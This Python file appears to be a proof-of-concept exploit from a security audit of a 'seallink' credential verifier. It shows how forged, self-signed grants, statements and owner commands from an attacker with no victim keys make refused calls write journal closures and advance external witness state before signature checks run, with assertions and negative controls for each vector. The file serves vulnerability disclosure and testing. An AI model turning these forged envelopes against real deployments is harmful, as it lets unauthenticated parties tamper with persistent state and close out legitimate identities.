"""PoC S3-1 [HIGH]: Unauthenticated Pre-Auth FencedJournal & External CAS Witness Mutation on REFUSE.

Demonstrates with strict Draft 2020-12 JSON Schema validation (enforce_schemas=True, require_jsonschema=True)
against unmodified commit e28f381 that an unauthenticated attacker holding ZERO victim keys can force durable
FencedJournal closure writes AND advance external CAS witness state (pos + commitment) on REFUSEd calls across:
  (A) verify_federation_disclosure (lines 17285-17300): arbitrary unrelated public ended origin_bundle injected via
      peer_ctx["issuer_origin_bundle"] against a NON-origin-bound trust_root_pin, BEFORE grant signature check (17350).
  (B) admit_and_reserve & verify_session_open (_verify_backing_grant_chain lines 14800, 14819): self-signed forged
      root_grant with recipient=attacker_key naming ANY public 0x0b-compromised issuer (or ended origin) writes
      CRED_ISSUER_CLOSED / SUBJECT_ENDED BEFORE root_grant signature check (14871).
  (C) verify_statement (expected_policy branch line 13316) & verify_owner_command (line 4791): unauthenticated forged
      envelopes mutate FencedJournal & external CAS witness BEFORE expected_policy / device_proof authentication.

Includes explicit POSITIVE EXPLOIT ASSERTIONS and NEGATIVE CONTROLS for every vector.
"""
from __future__ import annotations

import sys
from pathlib import Path
_HERE = str(Path(__file__).resolve().parent)
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)

import copy
from _harness_s3 import (
    CHAIN_SCOPE,
    GENESIS,
    FencedJournal,
    add_name,
    add_tx,
    bh,
    clean_ch,
    h32,
    kp,
    make_chain,
    make_ended_origin_bundle,
    make_verifier,
    sl,
    w_input,
)


def main() -> None:
    ch = make_chain(tip_h=750000, now=1770000000)

    # Trusted origin certifier id/cert-ca
    k_ca_o, k_ca_cred = kp("ca-owner"), kp("ca-cred")
    ca_reg = {"txid": h32("ca-reg"), "vout": 0}
    add_name(ch, "id/cert-ca", ca_reg, k_ca_o["owner_pol"], {"link": {"cred": k_ca_cred["xonly"]}}, first_h=748000, upd_h=748050)

    # Victim A: autonomous non-origin holder id/alice (for federation) + local executor id/host-a
    k_alice_o, k_alice_g = kp("alice-o"), kp("alice-g")
    alice_reg = {"txid": h32("alice-reg"), "vout": 0}
    add_name(ch, "id/alice", alice_reg, k_alice_o["owner_pol"], {"link": {"grant": k_alice_g["xonly"]}}, first_h=748100, upd_h=748200)
    k_exec = kp("host-a-rcpt")
    alice_tr_pin = {"name": "id/alice", "owner_policy": k_alice_o["owner_pol"], "registration": alice_reg}

    # Unrelated public ended origin id/dead-org on the blockchain (attacker needs ZERO keys of id/dead-org or id/alice!)
    k_dead_o = kp("dead-org-o")
    dead_reg = {"txid": h32("dead-reg"), "vout": 0}
    dead_oid, dead_ob = make_ended_origin_bundle(
        ch,
        prefix="dead-org",
        iss_name="id/cert-ca",
        iss_reg=ca_reg,
        iss_owner_pol=k_ca_o["owner_pol"],
        iss_cred_k=k_ca_cred,
        subj_name="id/dead-org",
        subj_reg=dead_reg,
        subj_owner_k=k_dead_o,
    )

    # Victim B: public actor id/broken-issuer who published an on-chain 0x0b break on an old link.grant policy
    k_brk_o, k_brk_old_g, k_brk_new_g = kp("brk-o"), kp("brk-old-g"), kp("brk-new-g")
    brk_reg = {"txid": h32("brk-reg"), "vout": 0}
    brk_upd1_tx = h32("brk-upd1")
    brk_break_tx = h32("brk-0x0b")
    brk_doc = {
        "compromised_policy": k_brk_old_g["role_pol"],
        "genesis": GENESIS,
        "h_c": 748500,
        "issuer": {"name": "id/broken-issuer", "registration": brk_reg},
        "name_input": {"txid": brk_upd1_tx, "vout": 0},
        "role": "grant",
        "type": "seallink-credential-break/1",
    }
    brk_frame = sl.encode_opreturn(0x0B, sl.signing_digest(brk_doc).hex(), h_c=748500).hex()
    add_name(
        ch,
        "id/broken-issuer",
        brk_reg,
        k_brk_o["owner_pol"],
        {"link": {"grant": k_brk_old_g["xonly"]}},
        first_h=748100,
        upd_h=748200,
        extra_updates=[
            {"txid": brk_upd1_tx, "confirmed_height": 748300, "value": {"link": {"grant": k_brk_old_g["xonly"]}}},
            {"txid": brk_break_tx, "confirmed_height": 748600, "value": {"link": {"grant": k_brk_new_g["xonly"]}}, "opreturn_hex": brk_frame},
        ],
    )

    # Attacker's own throwaway keypair (ZERO victim keys!)
    k_atk = kp("unauthenticated-attacker")

    v = make_verifier(trusted_origin_issuer_pins=[{"name": "id/cert-ca", "registration": ca_reg}])

    # =========================================================================
    # VECTOR A: verify_federation_disclosure (seallink_verifier.py:17285-17300)
    # =========================================================================
    ew_a: dict = {}
    j_a = FencedJournal(h32("j-fed-a"), external_witness=ew_a, write_token=1, chain_scope=CHAIN_SCOPE)
    init_c_a = j_a.commitment

    # Forged grant self-signed with k_atk (NOT id/alice's link.grant!)
    dummy_seal = {"script_policy": k_atk["owner_pol"], "txid": h32("dummy-seal-fed"), "vout": 0}
    forged_fed_gp = {
        "capabilities": [
            {
                "action": "mail/read",
                "quotas": [{"kind": "seallink/count", "max": "10", "resource": "mailbox:id/alice:work", "unit": "messages", "window": "term"}],
                "target": "mailbox:id/alice:work",
            }
        ],
        "executor": {"key": k_exec["xonly"], "name": "id/host-a"},
        "genesis": GENESIS,
        "issuer": {
            "name": "id/alice",
            "owner_policy": k_alice_o["owner_pol"],
            "registration": alice_reg,
            "role_policy": k_alice_g["role_pol"],
        },
        "network": "main",
        "not_after_height": 755000,
        "not_before_height": 749900,
        "recent_block": bh(749900),
        "recipient": {"key": k_atk["xonly"], "mode": "key"},
        "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": dummy_seal},
        "type": "seallink-grant/1",
    }
    forged_fed_grant = sl.sign_envelope(forged_fed_gp, [k_atk["sk"]])
    fed_policy = {
        "local_executor": {"key": k_exec["xonly"], "name": "id/host-a"},
        "local_executor_name": "id/host-a",
        "trust_root_pin": alice_tr_pin,
        "trusted_peers": ["id/peer-x"],
    }

    # NEGATIVE CONTROL A: Same unauthenticated forged grant WITHOUT issuer_origin_bundle refuses WIRE_SIGNATURE with ZERO journal/CAS writes
    ew_a_neg: dict = {}
    j_a_neg = FencedJournal(h32("j-fed-a-neg"), external_witness=ew_a_neg, write_token=1, chain_scope=CHAIN_SCOPE)
    res_a_neg = v.verify_federation_disclosure(
        fed_policy,
        {"peer_id": "id/peer-x", "phase": "screening"},
        forged_fed_grant,
        clean_ch(ch),
        journal=j_a_neg,
    )
    assert res_a_neg.verdict == "REFUSE" and res_a_neg.refusal_code == "WIRE_SIGNATURE", res_a_neg
    assert j_a_neg.pos == 0 and ew_a_neg["pos"] == 0 and len(j_a_neg.closures) == 0, (j_a_neg.pos, ew_a_neg)

    # POSITIVE EXPLOIT A: Adding ANY unrelated public ended origin_bundle in peer_ctx["issuer_origin_bundle"]
    # mutates journal.pos (0->1), external_witness["pos"] (0->1), commitment, and persists closure BEFORE signature check!
    res_a_pos = v.verify_federation_disclosure(
        fed_policy,
        {"issuer_origin_bundle": dead_ob, "peer_id": "id/peer-x", "phase": "screening"},
        forged_fed_grant,
        clean_ch(ch),
        journal=j_a,
    )
    assert res_a_pos.verdict == "REFUSE" and res_a_pos.refusal_code == "SUBJECT_ENDED", res_a_pos
    assert j_a.pos == 1 and ew_a["pos"] == 1 and j_a.commitment != init_c_a and ew_a["commitment"] == j_a.commitment
    assert f"origin:{dead_oid}" in j_a.closures and j_a.closures[f"origin:{dead_oid}"]["cause"] == "SUBJECT_ENDED"
    print(
        f"[PASS] Vector A (verify_federation_disclosure): unauthenticated REFUSE({res_a_pos.refusal_code}) mutated "
        f"journal.pos 0->{j_a.pos}, ew.pos 0->{ew_a['pos']}, persisted unrelated closure origin:{dead_oid[:12]}... "
        f"(neg control: REFUSE({res_a_neg.refusal_code}) with pos={j_a_neg.pos}, ew.pos={ew_a_neg['pos']})"
    )

    # =========================================================================
    # VECTOR B1 & B2: admit_and_reserve & verify_session_open (_verify_backing_grant_chain:14819, 14800)
    # =========================================================================
    exec_cfg = {"key": k_exec["xonly"], "name": "id/host-a"}
    forged_brk_gp = {
        "capabilities": [{"action": "mail/read", "target": "mailbox:id/broken-issuer:work"}],
        "executor": exec_cfg,
        "genesis": GENESIS,
        "issuer": {
            "name": "id/broken-issuer",
            "owner_policy": k_brk_o["owner_pol"],
            "registration": brk_reg,
            "role_policy": k_brk_old_g["role_pol"],  # public 0x0b-compromised policy!
        },
        "network": "main",
        "not_after_height": 755000,
        "not_before_height": 749900,
        "recent_block": bh(749900),
        "recipient": {"key": k_atk["xonly"], "mode": "key"},  # attacker controls recipient!
        "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": dummy_seal},
        "type": "seallink-grant/1",
    }
    # Self-signed by k_atk (NOT k_brk_old_g, NOT k_brk_new_g!)
    forged_brk_grant = sl.sign_envelope(forged_brk_gp, [k_atk["sk"]])
    forged_brk_gid = sl.object_id(forged_brk_gp)

    inv_p = {
        "action": "mail/read",
        "arguments": {"folder": "Inbox", "message_id": "m1"},
        "executor": exec_cfg,
        "exp": ch["now"] + 600,
        "genesis": GENESIS,
        "iat": ch["now"] - 10,
        "network": "main",
        "nonce": h32("forged-inv-n"),
        "proof_path": [{"grant_id": forged_brk_gid, "issuance_txid": h32("fake-itx")}],
        "target": "mailbox:id/broken-issuer:work",
        "type": "seallink-invocation/1",
    }
    inv_env = sl.sign_envelope(inv_p, [k_atk["sk"]])

    # NEGATIVE CONTROL B1: Same forged grant targeting a non-broken issuer (id/alice) refuses WIRE_SIGNATURE with ZERO journal writes
    forged_clean_gp = copy.deepcopy(forged_brk_gp)
    forged_clean_gp["issuer"] = {
        "name": "id/alice",
        "owner_policy": k_alice_o["owner_pol"],
        "registration": alice_reg,
        "role_policy": k_alice_g["role_pol"],
    }
    forged_clean_grant = sl.sign_envelope(forged_clean_gp, [k_atk["sk"]])
    forged_clean_gid = sl.object_id(forged_clean_gp)
    inv_clean_env = sl.sign_envelope(
        {**inv_p, "nonce": h32("forged-inv-n-neg"), "proof_path": [{"grant_id": forged_clean_gid, "issuance_txid": h32("fake-itx")}]},
        [k_atk["sk"]],
    )
    ew_b1_neg: dict = {}
    j_b1_neg = FencedJournal(h32("j-b1-neg"), external_witness=ew_b1_neg, write_token=1, chain_scope=CHAIN_SCOPE)
    res_b1_neg = v.admit_and_reserve(inv_clean_env, {"grants": [forged_clean_grant]}, clean_ch(ch), j_b1_neg, exec_cfg)
    assert res_b1_neg.verdict == "REFUSE" and res_b1_neg.refusal_code == "WIRE_SIGNATURE", res_b1_neg
    assert j_b1_neg.pos == 0 and ew_b1_neg["pos"] == 0

    # POSITIVE EXPLOIT B1 (admit_and_reserve): forged self-signed root_grant writes CRED_ISSUER_CLOSED BEFORE root_grant sig check!
    ew_b1: dict = {}
    j_b1 = FencedJournal(h32("j-b1-pos"), external_witness=ew_b1, write_token=1, chain_scope=CHAIN_SCOPE)
    res_b1_pos = v.admit_and_reserve(inv_env, {"grants": [forged_brk_grant]}, clean_ch(ch), j_b1, exec_cfg)
    assert res_b1_pos.verdict == "REFUSE" and res_b1_pos.refusal_code == "CRED_ISSUER_CLOSED", res_b1_pos
    assert j_b1.pos == 1 and ew_b1["pos"] == 1 and len(j_b1.closures) == 1
    print(
        f"[PASS] Vector B1 (admit_and_reserve -> _verify_backing_grant_chain:14819): unauthenticated REFUSE({res_b1_pos.refusal_code}) "
        f"mutated journal.pos 0->{j_b1.pos}, ew.pos 0->{ew_b1['pos']} "
        f"(neg control: REFUSE({res_b1_neg.refusal_code}) with pos={j_b1_neg.pos}, ew.pos={ew_b1_neg['pos']})"
    )

    # POSITIVE EXPLOIT B2 (verify_session_open): same forged self-signed root_grant mutates journal via verify_session_open!
    so_p = {
        "executor": exec_cfg,
        "exp": ch["now"] + 600,
        "genesis": GENESIS,
        "iat": ch["now"] - 10,
        "network": "main",
        "nonce": h32("forged-so-n"),
        "op": "open",
        "proof_path": [{"grant_id": forged_brk_gid, "issuance_txid": h32("fake-itx")}],
        "quotas": [],
        "slot_binding": "slot-atk",
        "type": "seallink-session-open/1",
    }
    so_env = sl.sign_envelope(so_p, [k_atk["sk"]])
    ew_b2: dict = {}
    j_b2 = FencedJournal(h32("j-b2-pos"), external_witness=ew_b2, write_token=1, chain_scope=CHAIN_SCOPE)
    res_b2_pos = v.verify_session_open(so_env, {"grants": [forged_brk_grant]}, clean_ch(ch), j_b2, exec_cfg)
    assert res_b2_pos.verdict == "REFUSE" and res_b2_pos.refusal_code == "CRED_ISSUER_CLOSED", res_b2_pos
    assert j_b2.pos == 1 and ew_b2["pos"] == 1 and len(j_b2.closures) == 1
    print(
        f"[PASS] Vector B2 (verify_session_open -> _verify_backing_grant_chain:14819): unauthenticated REFUSE({res_b2_pos.refusal_code}) "
        f"mutated journal.pos 0->{j_b2.pos}, ew.pos 0->{ew_b2['pos']}"
    )

    # =========================================================================
    # VECTOR C: verify_statement (expected_policy:13316) & verify_owner_command (4791)
    # =========================================================================
    st_p = {
        "genesis": GENESIS,
        "issuer": {"name": "id/broken-issuer", "owner_policy": k_brk_o["owner_pol"], "registration": brk_reg},
        "network": "main",
        "not_after": ch["now"] + 600,
        "not_before": ch["now"] - 60,
        "seq": 1,
        "statement_kind": "root-cancel",
        "subject": {"host_id": "id/host-a", "override_id": h32("ov-1")},
        "type": "seallink-statement/1",
    }
    # Signed by k_atk (NOT expected_policy k_brk_old_g!)
    forged_st = sl.sign_envelope(st_p, [k_atk["sk"]])
    ew_c1: dict = {}
    j_c1 = FencedJournal(h32("j-c1-pos"), external_witness=ew_c1, write_token=1, chain_scope=CHAIN_SCOPE)
    res_c1_pos = v.verify_statement(forged_st, clean_ch(ch), expected_policy=k_brk_old_g["role_pol"], journal=j_c1)
    assert res_c1_pos.verdict == "REFUSE" and res_c1_pos.refusal_code == "CRED_ISSUER_CLOSED", res_c1_pos
    assert j_c1.pos == 1 and ew_c1["pos"] == 1

    # Negative control C1: same forged statement when expected_policy is NOT compromised refuses WIRE_SIGNATURE with pos=0
    ew_c1_neg: dict = {}
    j_c1_neg = FencedJournal(h32("j-c1-neg"), external_witness=ew_c1_neg, write_token=1, chain_scope=CHAIN_SCOPE)
    res_c1_neg = v.verify_statement(forged_st, clean_ch(ch), expected_policy=k_brk_new_g["role_pol"], journal=j_c1_neg)
    assert res_c1_neg.verdict == "REFUSE" and res_c1_neg.refusal_code == "WIRE_SIGNATURE", res_c1_neg
    assert j_c1_neg.pos == 0 and ew_c1_neg["pos"] == 0
    print(
        f"[PASS] Vector C1 (verify_statement expected_policy:13316): unauthenticated REFUSE({res_c1_pos.refusal_code}) "
        f"mutated journal.pos 0->{j_c1.pos}, ew.pos 0->{ew_c1['pos']} "
        f"(neg control: REFUSE({res_c1_neg.refusal_code}) with pos={j_c1_neg.pos})"
    )

    # Vector C2: verify_owner_command (line 4791) mutates journal on ended origin BEFORE checking device_proof (line 4810)
    oc_p = {
        "arguments": {"reason": "test", "session_id": h32("sid-1")},
        "command": "session-terminate",
        "exp": ch["now"] + 600,
        "genesis": GENESIS,
        "iat": ch["now"] - 10,
        "level": 1,
        "network": "main",
        "nonce": h32("oc-forged-n"),
        "owner": "id/dead-org",
        "target_executor": "id/host-a",
        "type": "seallink-owner-command/1",
    }
    forged_oc = sl.sign_envelope(oc_p, [k_atk["sk"]])  # unenrolled attacker key, device_proof=None!
    ew_c2: dict = {}
    j_c2 = FencedJournal(h32("j-c2-pos"), external_witness=ew_c2, write_token=1, chain_scope=CHAIN_SCOPE)
    res_c2_pos = v.verify_owner_command(
        forged_oc,
        None,
        False,
        clean_ch(ch),
        trust_root_pin={"name": "id/dead-org", "owner_policy": k_dead_o["owner_pol"], "registration": dead_reg},
        journal=j_c2,
        origin_bundle=dead_ob,
        expected_target_executor="id/host-a",
    )
    assert res_c2_pos.verdict == "REFUSE" and res_c2_pos.refusal_code == "SUBJECT_ENDED", res_c2_pos
    assert j_c2.pos == 1 and ew_c2["pos"] == 1
    print(
        f"[PASS] Vector C2 (verify_owner_command:4791): unauthenticated (device_proof=None) REFUSE({res_c2_pos.refusal_code}) "
        f"mutated journal.pos 0->{j_c2.pos}, ew.pos 0->{ew_c2['pos']}"
    )
    print("ALL S3-1 ASSERTIONS PASSED!")


if __name__ == "__main__":
    main()
